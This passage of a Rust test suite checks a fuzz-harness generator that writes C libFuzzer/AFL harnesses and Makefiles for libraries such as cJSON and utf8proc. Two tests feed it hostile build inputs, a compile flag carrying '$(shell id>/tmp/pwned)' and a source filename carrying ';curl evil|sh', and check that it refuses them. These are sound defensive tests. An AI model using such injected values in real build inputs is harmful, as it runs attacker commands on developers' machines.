            target_sources: vec![PathBuf::from("/tmp/p.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("char *name = bhf_c_string(&Cur, 4096)"),
            "an ordinary trailing string must stay on bhf_c_string: {main}"
        );
        assert!(
            !main.contains("bhf_c_format_string"),
            "must not neutralise a non-variadic ordinary string: {main}"
        );
    }

    #[test]
    fn char_double_pointer_with_count_allocates_a_string_array() {
        // cJSON_CreateStringArray(const char *const *strings, int count): the array
        // and count must agree — allocate `count` strings, not one cursor + an
        // independently-fuzzed count (which over-reads strings[1..count]).
        let (_out_guard, out) = temp_dir("strarr");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-STRARR".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/cJSON.c"),
            target: cfunction("cJSON_CreateStringArray"),
            params: vec![
                CParameter {
                    name: "strings".to_owned(),
                    c_type: "const char *const *".to_owned(),
                },
                CParameter {
                    name: "count".to_owned(),
                    c_type: "int".to_owned(),
                },
            ],
            return_type: "void *".to_owned(),
            target_includes: vec!["cJSON.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/cJSON.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        // The array is allocated to `count` decoded strings; count mirrors that N.
        assert!(
            main.contains("const char **strings = (const char **)calloc(_bhf_n_strings"),
            "{main}"
        );
        assert!(
            main.contains("strings[_bhf_i_strings] = bhf_c_string(&Cur, 256)"),
            "{main}"
        );
        assert!(
            main.contains("int count = (int)_bhf_count_strings"),
            "{main}"
        );
        // The strings and the array are freed.
        assert!(
            main.contains("free((void *)strings[_bhf_i_strings])"),
            "{main}"
        );
    }

    #[test]
    fn plural_file_paths_use_one_real_null_terminated_tempfile_vector() {
        for (name, c_type, expected_storage) in [
            (
                "filenames",
                "const char **",
                "const char *_bhf_paths_filenames[2]",
            ),
            (
                "wfilenames",
                "const wchar_t **",
                "const wchar_t *_bhf_paths_wfilenames[2]",
            ),
        ] {
            let params = vec![
                CParameter {
                    name: name.to_owned(),
                    c_type: c_type.to_owned(),
                },
                CParameter {
                    name: "block_size".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ];
            let emissions = build_param_decoders(
                &params,
                &TypeRegistry::default(),
                &[],
                None,
                false,
                false,
                DecoderLimits::default(),
                "archive_read_open_filenames",
                false,
            )
            .unwrap();
            assert_eq!(emissions.len(), 2);
            assert!(
                emissions[0].decl.contains("bhf_make_tempfile(Data, Size")
                    && emissions[0].decl.contains(expected_storage)
                    && emissions[0].decl.contains("NULL"),
                "plural file input must be a fuzz-backed, NULL-terminated path vector: {}",
                emissions[0].decl
            );
            assert!(
                emissions[0]
                    .free
                    .as_deref()
                    .is_some_and(|free| free.contains("unlink")),
                "temp file must be removed"
            );
            assert!(
                emissions[1].decl.contains("block_size")
                    && emissions[1].decl.contains("10240")
                    && !emissions[1].decl.contains("_bhf_count")
                    && !emissions[1].decl.contains("_bhf_n_filenames"),
                "block_size is a stable read chunk size, not fuzz data or the number of filenames: {}",
                emissions[1].decl
            );
        }
    }

    #[test]
    fn const_input_buffer_is_nul_terminated_only_with_a_nullterm_mode_enum() {
        // #468: utf8proc_map(const u8 *str, ssize_t strlen, ..., utf8proc_option_t
        // options) has a UTF8PROC_NULLTERM option that makes the callee IGNORE
        // strlen and read until a NUL. The raw libFuzzer `Data` span isn't
        // NUL-terminated, so that over-reads. When such a NULLTERM-mode enum is a
        // parameter, the const input buffer must be a NUL-terminated COPY.
        let defs = c_parser::parse_c_type_defs("typedef enum { OPT_NULLTERM, OPT_STABLE } opt_t;")
            .unwrap();
        let (_with_guard, with_dir) = temp_dir("nullterm");
        let (_without_guard, without_dir) = temp_dir("nullterm");
        let mk = |with_enum: bool, output_dir: PathBuf| {
            let mut params = vec![
                CParameter {
                    name: "str".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "len".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ];
            if with_enum {
                params.push(CParameter {
                    name: "options".to_owned(),
                    c_type: "opt_t".to_owned(),
                });
            }
            GenerateCDirectArgs {
                environment: None,
                decoder_limits: Default::default(),
                force: false,
                lifecycle: Vec::new(),
                drive_plan: None,
                harness_id: "H-NT".to_owned(),
                output_dir,
                source_path: PathBuf::from("/tmp/u.c"),
                target: cfunction("u_map"),
                params,
                return_type: "int".to_owned(),
                target_includes: vec!["u.h".to_owned()],
                target_includes_dirs: vec![PathBuf::from("/tmp")],
                target_sources: vec![PathBuf::from("/tmp/u.c")],
                compile_flags: Vec::new(),
                target_declared_in_header: false,
                c_runtime_include: PathBuf::from("/tmp/c_runtime"),
                type_defs: vec![defs.clone()],
                result_cleanup: None,
            }
        };

        // With the NULLTERM-mode enum: NUL-terminated copy, never raw `(...)Data`.
        let with = generate_c_direct_harness(mk(true, with_dir.clone())).unwrap();
        let m = fs::read_to_string(&with.main_c).unwrap();
        assert!(
            m.contains("char *_bhf_ntbuf_str = (char *)malloc(_bhf_ntlen_str + 1)")
                && m.contains("_bhf_ntbuf_str[_bhf_ntlen_str] = 0")
                && m.contains("len = (size_t)(_bhf_ntbuf_str ? _bhf_ntlen_str : 0)"),
            "NULLTERM-mode enum present -> NUL-terminated copy: {m}"
        );
        assert!(
            !m.contains("const char * str = (const char *)Data"),
            "must NOT use the zero-copy raw span when a NULLTERM mode exists: {m}"
        );

        // Without it (no NULLTERM-mode enum): keep the zero-copy, ASan-redzone-
        // backed raw span so real over-reads past the length are still caught.
        let without = generate_c_direct_harness(mk(false, without_dir.clone())).unwrap();
        let m2 = fs::read_to_string(&without.main_c).unwrap();
        assert!(
            m2.contains("const char * str = (const char *)Data"),
            "no NULLTERM mode -> zero-copy raw Data preserved (no regression): {m2}"
        );
        assert!(
            !m2.contains("_bhf_ntbuf_str"),
            "must NOT NUL-terminate an ordinary length-delimited buffer: {m2}"
        );
    }

    #[test]
    fn whole_tu_source_include_renames_its_main() {
        // A target reached by #include'ing its whole .c TU (to call a static fn):
        // if that TU has its own `int main` (tinyexpr repl.c), the harness driver's
        // `main` collides ("redefinition of 'main'"). The source include must be
        // wrapped so the TU's `main` is renamed; a plain .h include is not.
        let (_out_guard, out) = temp_dir("tu-main");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-TU".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/repl.c"),
            target: cfunction("eval"),
            params: vec![CParameter {
                name: "expr".to_owned(),
                c_type: "const char *".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: vec!["repl.c".to_owned(), "tinyexpr.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/repl.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        // The .c whole-TU include is wrapped so its `main` is renamed.
        assert!(
            main.contains("#define main bhf_included_main_")
                && main.contains("#include \"repl.c\"")
                && main.contains("#undef main"),
            "source TU include must rename its main:\n{main}"
        );
        // After the whole-TU include, the standard allocator names are restored so a
        // project's macro-poison (tomlc99's `#define free(x) error`) can't break the
        // harness's own free/malloc below.
        assert!(
            main.contains("#undef free") && main.contains("#undef malloc"),
            "whole-TU include must restore the standard allocators:\n{main}"
        );
        // The .h include is NOT wrapped.
        assert!(main.contains("#include \"tinyexpr.h\""), "{main}");
        let define_idx = main.find("#define main bhf_included_main_").unwrap();
        let h_idx = main.find("#include \"tinyexpr.h\"").unwrap();
        // The .h include line itself is a plain `#include` (no define right before it
        // on its own line) — sanity that the wrapper is specific to the .c include.
        assert!(define_idx < main.find("#include \"repl.c\"").unwrap());
        let _ = h_idx;
    }

    #[test]
    fn rejects_command_injection_in_compile_flags() {
        let (_out_guard, out) = temp_dir("inject-flag");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C001".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/source.c"),
            target: cfunction("parse"),
            params: vec![CParameter {
                name: "n".to_owned(),
                c_type: "int".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/source.c")],
            // Hostile -D define from an untrusted compile_commands.json.
            compile_flags: vec!["-DX=y$(shell id>/tmp/pwned)".to_owned()],
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let err = generate_c_direct_harness(args).unwrap_err();
        assert!(
            matches!(err, HarnessGenError::UnsafeBuildInput(_)),
            "expected UnsafeBuildInput, got {err:?}"
        );
        assert!(
            !out.join("Makefile").exists(),
            "no Makefile should be written when an input is refused"
        );
    }

    #[test]
    fn sequence_orphan_length_param_is_bounded_to_the_handle_size() {
        // #468: in a sequence harness the lifecycle handle is param 0 (passed as
        // `&_bhf_handle`, a single element) and excluded from the step's decoded
        // params. A `strlen`-style length DESCRIBING that handle is then the first
        // decoded param with no preceding buffer, so build_param_decoders would
        // decode it as an arbitrary `bhf_i64` — and `op(&_bhf_handle, strlen, ...)`
        // reads `strlen` bytes out of a 1-element handle (utf8proc_decompose) -> a
        // spurious heap-buffer-overflow. Bound that leading length to the handle's
        // own byte size; a smaller-than-buffer length is always sound.
        let defs = c_parser::parse_c_type_defs("typedef long ssize_t;").unwrap();
        let registry = TypeRegistry::from_defs([&defs]);
        let step = CLifecycleStep {
            name: "utf8proc_decompose".to_owned(),
            // handle (str) already dropped by c_lifecycle_function_to_step's skip(1)
            params: vec![
                CParameter {
                    name: "strlen".to_owned(),
                    c_type: "ssize_t".to_owned(),
                },
                CParameter {
                    name: "options".to_owned(),
                    c_type: "int".to_owned(),
                },
            ],
            return_type: "ssize_t".to_owned(),
            role: CStepRole::Operation,
        };
        let emission = build_c_sequence_step_emission(
            &step,
            "_bhf_step0",
            "_bhf_step0_result",
            &registry,
            DecoderLimits::default(),
            false,
        )
        .expect("emission");
        let strlen_decl = &emission.params[0].decl;
        assert!(
            strlen_decl.contains("bhf_bounded_length(&Cur, 0, sizeof _bhf_handle)"),
            "orphan length must be bounded to the handle size, got: {strlen_decl}"
        );
        assert!(
            !strlen_decl.contains("bhf_i64(&Cur)"),
            "orphan length must NOT be an unbounded bhf_i64: {strlen_decl}"
        );
    }

    #[test]
    fn sequence_leading_non_length_param_is_not_bounded() {
        // Guard: a normal leading scalar (not a length name) keeps its standalone
        // decoder — the #468 bounding must fire ONLY for handle-describing lengths.
        let defs = c_parser::parse_c_type_defs("typedef int dummy_t;").unwrap();
        let registry = TypeRegistry::from_defs([&defs]);
        let step = CLifecycleStep {
            name: "session_step".to_owned(),
            params: vec![CParameter {
                name: "delta".to_owned(),
                c_type: "int".to_owned(),
            }],
            return_type: "int".to_owned(),
            role: CStepRole::Operation,
        };
        let emission = build_c_sequence_step_emission(
            &step,
            "_bhf_step0",
            "_bhf_step0_result",
            &registry,
            DecoderLimits::default(),
            false,
        )
        .expect("emission");
        assert!(
            !emission.params[0].decl.contains("sizeof _bhf_handle"),
            "non-length leading param must not be handle-bounded: {}",
            emission.params[0].decl
        );
    }

    #[test]
    fn out_param_struct_scratch_zero_inits_nonconst_struct_pointer() {
        let defs = c_parser::parse_c_type_defs("typedef struct { int a; int b; } wav_t;").unwrap();
        let registry = TypeRegistry::from_defs([&defs]);
        // Non-const pointer to a concrete struct: a parser's output -> zeroed
        // scratch passed by address, consuming no fuzz cursor.
        let e = out_param_struct_scratch("wav_t *", "pWav", &registry, &[]).expect("scratch");
        assert!(e.decl.contains("wav_t _bhf_out_pWav;"), "{}", e.decl);
        assert!(
            e.decl
                .contains("memset(&_bhf_out_pWav, 0, sizeof _bhf_out_pWav)"),
            "{}",
            e.decl
        );
        assert_eq!(e.arg, "&_bhf_out_pWav");
        // A const pointee is a genuine input the callee reads -> never zeroed.
        assert!(out_param_struct_scratch("const wav_t *", "in", &registry, &[]).is_none());
        // Scalars and unresolvable/opaque pointees are not stack-declarable structs.
        assert!(out_param_struct_scratch("int *", "n", &registry, &[]).is_none());
        assert!(out_param_struct_scratch("unknown_t *", "x", &registry, &[]).is_none());
    }

    #[test]
    fn out_param_struct_scratch_uses_visible_inplace_lifecycle() {
        let defs = c_parser::parse_c_type_defs(
            "typedef struct { void *zone; int value; } msgpack_unpacked;",
        )
        .unwrap();
        let registry = TypeRegistry::from_defs([&defs]);
        let lifecycle = vec![CHandleLifecycle {
            handle_type: "msgpack_unpacked".to_owned(),
            init: Some("msgpack_unpacked_init".to_owned()),
            delete: Some("msgpack_unpacked_destroy".to_owned()),
            init_returns_handle: false,
            init_args: Vec::new(),
        }];
        let emission =
            out_param_struct_scratch("msgpack_unpacked *", "result", &registry, &lifecycle)
                .expect("lifecycle-backed output scratch");
        assert!(
            emission
                .decl
                .contains("msgpack_unpacked_init(&_bhf_out_result)"),
            "{}",
            emission.decl
        );
        assert_eq!(
            emission.free.as_deref(),
            Some("msgpack_unpacked_destroy(&_bhf_out_result)")
        );
    }

    #[test]
    fn status_constructed_output_uses_delete_only_lifecycle_after_success() {
        let (_out_guard, out) = temp_dir("status-output-cleanup");
        let defs =
            c_parser::parse_c_type_defs("typedef struct { void *code; int flags; } regex_t;")
                .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: vec![CHandleLifecycle {
                handle_type: "regex_t".to_owned(),
                init: None,
                delete: Some("regfree".to_owned()),
                init_returns_handle: false,
                init_args: Vec::new(),
            }],
            drive_plan: None,
            harness_id: "H-REGCOMP".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/regex.c"),
            target: cfunction("regcomp"),
            params: vec![
                CParameter {
                    name: "preg".to_owned(),
                    c_type: "regex_t *".to_owned(),
                },
                CParameter {
                    name: "pattern".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "cflags".to_owned(),
                    c_type: "int".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["regex.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/regex.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
            result_cleanup: None,
        };
        let generated = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&generated.main_c).unwrap();
        assert!(
            main.contains("if (R == 0) regfree(&_bhf_out_preg)"),
            "{main}"
        );
        let _ = fs::remove_dir_all(out);
    }

    #[test]
    fn struct_scratch_rejects_callback_structs_with_fn_pointer_fields() {
        // Campaign fix: a callback/vtable struct (libcbor cbor_callbacks) must NOT
        // be zero-memset as scratch — NULL fn pointers cause a self-inflicted
        // NULL-deref FP. Both scratch paths must decline so the struct-field
        // decoder (with no-op trampolines) handles it instead.
        let defs = c_parser::parse_c_type_defs(
            "typedef struct { void (*on_int)(void *, int); void (*on_str)(void *, const char *); int flags; } cbor_callbacks;",
        )
        .unwrap();
        let registry = TypeRegistry::from_defs([&defs]);
        assert!(
            out_param_struct_scratch("cbor_callbacks *", "cb", &registry, &[]).is_none(),
            "out-param scratch must decline a fn-pointer-bearing struct"
        );
        assert!(
            parser_config_struct_scratch("const cbor_callbacks *", "cb", &registry).is_none(),
            "config scratch must decline a fn-pointer-bearing struct"
        );
        // A plain POD struct is still accepted as scratch.
        let pod = c_parser::parse_c_type_defs("typedef struct { int a; int b; } pod_t;").unwrap();
        let reg2 = TypeRegistry::from_defs([&pod]);
        assert!(out_param_struct_scratch("pod_t *", "o", &reg2, &[]).is_some());
    }

    #[test]
    fn constructor_drive_loop_pumps_handle_and_folds_destroy() {
        // A constructor returning an opaque handle (`plm_t *`) must, after
        // building the handle, pump the decode siblings so the deep decoder is
        // exercised, then destroy — all under one `if (R)` guard.
        let (_out_guard, out) = temp_dir("drive");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: Some(CDrivePlan {
                steps: vec![
                    CDriveStep {
                        name: "plm_decode_video".to_owned(),
                        breaks_on_null: true,
                    },
                    CDriveStep {
                        name: "plm_pump_void".to_owned(),
                        breaks_on_null: false,
                    },
                ],
                destroy: Some("plm_destroy".to_owned()),
            }),
            harness_id: "H-DRV".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/plm.c"),
            target: cfunction("plm_create_with_memory"),
            params: vec![
                CParameter {
                    name: "bytes".to_owned(),
                    c_type: "uint8_t *".to_owned(),
                },
                CParameter {
                    name: "length".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "plm_t *".to_owned(),
            target_includes: vec!["plm.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![],
            compile_flags: vec![],
            // Macro-wrapped public declarations (libjpeg's real EXTERN form)
            // can evade the declaration scanner; the exact recipe must still
            // activate from the canonical included header.
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            // The destroy is folded into the if(R) block, so a separately
            // supplied cleanup must be dropped (else double-free / NULL-deref).
            result_cleanup: Some("should_be_dropped(R)".to_owned()),
        };
        let files = generate_c_direct_harness(args).expect("generate");
        let main = fs::read_to_string(&files.main_c).unwrap();
        assert!(
            main.contains("plm_t * R = plm_create_with_memory("),
            "constructs the handle from the fuzz bytes:\n{main}"
        );
        assert!(
            main.contains("if (R) {"),
            "drive loop guarded on a non-NULL handle:\n{main}"
        );
        assert!(
            main.contains("if (!plm_decode_video(R)) break;"),
            "pointer-returning pump stops early at end-of-stream:\n{main}"
        );
        assert!(
            main.contains("plm_pump_void(R);"),
            "non-pointer pump runs to the cap:\n{main}"
        );
        assert!(
            main.contains("< 64;"),
            "per-pump iteration cap is emitted:\n{main}"
        );
        assert!(
            main.contains("plm_destroy(R);"),
            "destroy folded into the if(R) block:\n{main}"
        );
        assert!(
            !main.contains("should_be_dropped"),
            "separate result_cleanup is dropped when a drive plan is present:\n{main}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn byte_stream_decoder_emits_per_byte_loop() {
        // PX4 st24_decode(uint8_t byte, uint8_t *rssi, ...): the harness must feed
        // the whole input one byte at a time, not make a single fuzzed call.
        let (_out_guard, out) = temp_dir("bytestream");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C900".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/st24.c"),
            target: cfunction("st24_decode"),
            params: vec![
                CParameter {
                    name: "byte".to_owned(),
                    c_type: "uint8_t".to_owned(),
                },
                CParameter {
                    name: "rssi".to_owned(),
                    c_type: "uint8_t *".to_owned(),
                },
                CParameter {
                    name: "count".to_owned(),
                    c_type: "uint16_t *".to_owned(),
                },
                CParameter {
                    name: "max".to_owned(),
                    c_type: "uint16_t".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["st24.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/st24.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("for (size_t _bhf_i = 0; _bhf_i < Size; ++_bhf_i)"),
            "byte-stream loop missing:\n{main}"
        );
        assert!(
            main.contains("st24_decode((Data[_bhf_i])"),
            "first arg must be the streamed byte:\n{main}"
        );
        // The byte param is NOT decoded from the cursor as a standalone value.
        assert!(
            !main.contains("uint8_t byte ="),
            "byte must be the loop var, not decoded"
        );
    }

    #[test]
    fn rejects_command_injection_in_source_path() {
        let (_out_guard, out) = temp_dir("inject-src");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C002".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/source.c"),
            target: cfunction("parse"),
            params: vec![CParameter {
                name: "n".to_owned(),
                c_type: "int".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            // Hostile source filename in the scanned tree.
            target_sources: vec![PathBuf::from("/tmp/a;curl evil|sh.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let err = generate_c_direct_harness(args).unwrap_err();
        assert!(matches!(err, HarnessGenError::UnsafeBuildInput(_)));
    }

    #[test]
    fn generate_c_direct_harness_emits_main_and_makefile() {
        let (_out_guard, out) = temp_dir("emit");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C001".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/source.c"),
            target: cfunction("parse"),
            params: vec![
                CParameter {
                    name: "input".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "max_len".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/source.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("LLVMFuzzerTestOneInput"));
        assert!(
            main.contains(
                "#if defined(BHF_WINDOWS_CRT) || defined(__APPLE__)\n#define BHF_PUBLISH_INPUT(data, size) ((void)0)"
            ) && main.contains("BHF_PUBLISH_INPUT(Data, Size);"),
            "Windows and macOS harnesses must omit the Linux-only weak runtrace hook:\n{main}"
        );
        // (const char *, size_t) gets pair-detected as a buffer/length view over
        // Data + Size: the callee is GIVEN the length and must respect it, so the
        // buffer borrows Data directly (no NUL copy). An over-read past the stated
        // length is then a REAL bug, not masked by a fabricated terminator.
        assert!(main.contains("const char * input = (const char *)Data"));
        assert!(main.contains("size_t max_len = (size_t)Size"));
        assert!(main.contains("int R = parse(input, max_len);"));
        // The embedded driver passes each input in a heap allocation of
        // exactly its size (one byte when empty), on file replay and in the
        // framed loop, as libFuzzer does: no slack byte and no NUL, so a read
        // one past a buffer that views the input is reported in every lane.
        assert!(main.contains("malloc((size_t)(n ? n : 1))"));
        assert!(main.contains("malloc(len ? (size_t)len : 1)"));
        for old in [
            "malloc((size_t)(n ? n : 1) + 1)",
            "b[r] = 0;",
            "malloc(cap + 1)",
            "buf[len] = 0;",
        ] {
            assert!(!main.contains(old), "the driver still pads: {old}");
        }

        let mk = fs::read_to_string(&result.makefile).unwrap();
        assert!(mk.contains("ifeq ($(origin CC), default)"));
        assert!(mk.contains("CC = clang"));
        // #399: the harness ships its own driver main; the default build has the
        // coverage it reads and does NOT link libFuzzer's own main.
        crate::compiler_family::assert_default_clang_coverage(&mk, "BHF_CFLAGS ?=");
        crate::fuzzing_build_mode::assert_every_target_compile_defines_it(&mk, "/tmp/source.c");
        // The DEFAULT build's compile flags carry no libFuzzer; libFuzzer is a
        // separate opt-in target (`make libfuzzer`) for external drivers
        // (Mayhem/libFuzzer/honggfuzz), so `-fsanitize=fuzzer` appears only there.
        let cflags_line = mk
            .lines()
            .find(|l| l.trim_start().starts_with("BHF_CFLAGS ?="))
            .expect("the default build's BHF_CFLAGS line");
        assert!(
            !cflags_line.contains("fuzzer"),
            "default CFLAGS must not enable libFuzzer:\n{mk}"
        );
        assert!(
            mk.contains("libfuzzer: main_libfuzzer"),
            "opt-in libFuzzer target must exist:\n{mk}"
        );
        assert!(
            mk.contains("-fsanitize=fuzzer,address,undefined"),
            "libFuzzer target must link libFuzzer:\n{mk}"
        );
        // UBSan runs with halt_on_error under the engine, so the type/alignment
        // checks that fire on legitimate-but-UB code (typed callbacks called
        // through a generic fn-pointer, unaligned binary-parser reads) abort on
        // every input and the target reports a runtime error with 0 execs. We
        // subtract exactly the OSS-Fuzz-excluded set after -fsanitize=undefined.
        assert!(
            mk.contains("-fsanitize=address,undefined -fno-sanitize=function,vptr,alignment"),
            "default recipe must subtract FP-prone UBSan checks:\n{mk}"
        );
        assert!(mk.contains("main.c"));
        assert!(
            mk.contains("-include ../../c_compat.mk")
                && mk.contains("$(SECTION_FLAGS) $(C_COMPAT_FLAGS)"),
            "C harnesses must honor the auto-detected legacy compatibility cache:\n{mk}"
        );
        assert!(
            mk.contains("SECTION_FLAGS ?= -ffunction-sections -fdata-sections")
                && mk.contains("BHF_GC_LDFLAGS_GNU = -Wl,--gc-sections")
                && mk.contains("$(call BHF_SECTION_LDFLAGS,$(CC))"),
            "C harnesses must discard unreachable dependency sections:\n{mk}"
        );
        assert!(
            mk.contains("afl-clang-fast"),
            "Makefile should declare an AFL build path"
        );
        assert!(
            mk.contains("DBHF_AFL"),
            "Makefile should compile AFL build with -DBHF_AFL"
        );
        // A name that starts with it: `WINAFL_CFLAGS` (the WinAFL lane) is not
        // in AFL's namespace.
        let words: Vec<&str> = mk
            .split(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
            .collect();
        assert!(
            !words.contains(&"AFL_CC") && !words.contains(&"AFL_CFLAGS"),
            "Makefile must not use the reserved AFL_ env-var prefix",
        );
        assert!(
            main.contains("BHF_AFL"),
            "main.c should #ifdef-guard the AFL persistent loop"
        );
        assert!(
            main.contains("LLVMFuzzerTestOneInput"),
            "main.c should still emit the libFuzzer entrypoint as the default"
        );
    }

    #[test]
    fn build_context_link_flags_reach_every_c_link_line_not_the_compile_flags() {
        let (_out_guard, out) = temp_dir("ldflags");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C002".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/source.c"),
            target: cfunction("parse"),
            params: vec![CParameter {
                name: "value".to_owned(),
                c_type: "int".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/source.c")],
            compile_flags: vec![
                "-DWIDGET=1".to_owned(),
                "@bhf-build-context-ldflag=-lws2_32".to_owned(),
            ],
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let mk = fs::read_to_string(&result.makefile).unwrap();
        assert!(
            mk.lines()
                .any(|line| line.trim_end() == "BUILD_CONTEXT_LDFLAGS = -lws2_32"),
            "{mk}"
        );
        let compile_db_flags = mk
            .lines()
            .find(|line| line.starts_with("COMPILE_DB_FLAGS ="))
            .unwrap();
        assert_eq!(compile_db_flags.trim_end(), "COMPILE_DB_FLAGS = -DWIDGET=1");
        let links: Vec<&str> = mk
            .lines()
            .filter(|line| line.starts_with('\t') && line.contains("-o $@ main.c"))
            .collect();
        assert!(!links.is_empty(), "{mk}");
        for line in links {
            assert!(
                line.contains("$(BUILD_CONTEXT_LDFLAGS) $(call BHF_SECTION_LDFLAGS,"),
                "{line}"
            );
        }
    }

    #[test]
    fn project_include_dirs_use_iquote_so_system_headers_win() {
        // #366: a project include dir passed as `-I` can shadow a system
        // header of the same name (e.g. capnproto's C++ endian.h shadowing
        // <endian.h>). `-isystem` does NOT fix this (those dirs still precede
        // the built-in system dirs), but `-iquote` does: it is searched only
        // for quoted `#include "..."`, never for angle `#include <...>`. The
        // harness includes its target header via quoted include, so -iquote
        // resolves it while angle system includes resolve to the real header.
        // It is ALSO passed as `-idirafter` so a library whose own source uses an
        // ANGLED self-include (`#include <cwalk.h>`, a common `src/`+`include/`
        // convention) still resolves — searched AFTER the system dirs, so a real
        // system header of the same name still wins (no shadowing).
        let (_out_guard, out) = temp_dir("iquote");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-ISYS".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/source.c"),
            target: cfunction("parse"),
            params: vec![CParameter {
                name: "input".to_owned(),
